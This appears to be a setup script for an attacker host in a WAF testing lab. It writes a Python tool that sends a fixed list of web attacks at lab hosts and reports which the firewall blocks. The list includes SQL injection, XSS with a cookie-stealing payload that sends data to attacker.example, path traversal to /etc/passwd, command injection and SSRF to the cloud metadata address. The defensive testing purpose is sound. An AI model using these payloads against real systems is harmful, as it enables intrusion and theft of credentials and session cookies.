# attacker: somewhere on the internet. web-attacks (ours, below) replays the attacks the shop's last security review found against
# the shop, one request each, and prints the HTTP status every one got: 200 means it reached the shop,
# 403 means the WAF stopped it, 000 means nothing answered. --target http://shop goes around the WAF.
pkill lldpd 2>/dev/null
sysctl -qw net.ipv6.conf.all.disable_ipv6=1
ip link set eth1 mtu 1500
ip addr add 203.0.113.66/24 dev eth1
ip route add default via 203.0.113.1
mkdir -p /opt/webattacks
cat > /opt/webattacks/web-attacks.py <<'PY'
"""Replay the security review's attacks, one request each (ours). Only lab names: waf and shop."""
import argparse, urllib.error, urllib.request

ATTACKS = [  # name, method, path, form body (None for GET)
    ("sqli-login",     "POST", "/login",  "user=%27+OR+1%3D1--&pass=x"),                          # ' OR 1=1--
    ("sqli-union",     "GET",  "/search?q=%27+UNION+SELECT+username%2Cpassword+FROM+users--", None),
    ("xss-search",     "GET",  "/search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E", None),         # <script>alert(1)</script>
    ("xss-review",     "POST", "/review", "product=7&text=%3Cscript%3Enew+Image().src%3D%27%2F%2Fattacker.example%2F%3Fc%3D%27%2Bdocument.cookie%3C%2Fscript%3E"),
    ("traversal",      "GET",  "/download?f=..%2F..%2Fetc%2Fpasswd", None),                    # ../../etc/passwd
    ("cmd-pipe",       "GET",  "/ping?host=warehouse+%7C+whoami", None),                        # warehouse | whoami
    ("cmd-semicolon",  "GET",  "/ping?host=warehouse%3B+id", None),                             # warehouse; id
    ("ssrf-metadata",  "POST", "/stock",  "url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F"),
    ("crs-test",       "GET",  "/?foo=/etc/passwd&bar=/bin/sh", None),                          # CRS's own install test
]

ap = argparse.ArgumentParser()
ap.add_argument("--target", default="http://waf")
ap.add_argument("only", nargs="*", help="attack names (default: all)")
a = ap.parse_args()
for name, method, path, body in ATTACKS:
    if a.only and name not in a.only:
        continue
    req = urllib.request.Request(a.target.rstrip("/") + path, data=body.encode() if body else None, method=method,
                                 headers={"User-Agent": "Mozilla/5.0 (attacker)"})
    if body:
        req.add_header("Content-Type", "application/x-www-form-urlencoded")
    try:
        with urllib.request.urlopen(req, timeout=3) as r:
            code = r.status
    except urllib.error.HTTPError as e:
        code = e.code
    except Exception:
        code = 0
    print(f"{code:03d} {name:14s} {method} {path}")
PY
printf '#!/bin/sh\nexec python3 /opt/webattacks/web-attacks.py "$@"\n' > /usr/local/bin/web-attacks
chmod +x /usr/local/bin/web-attacks
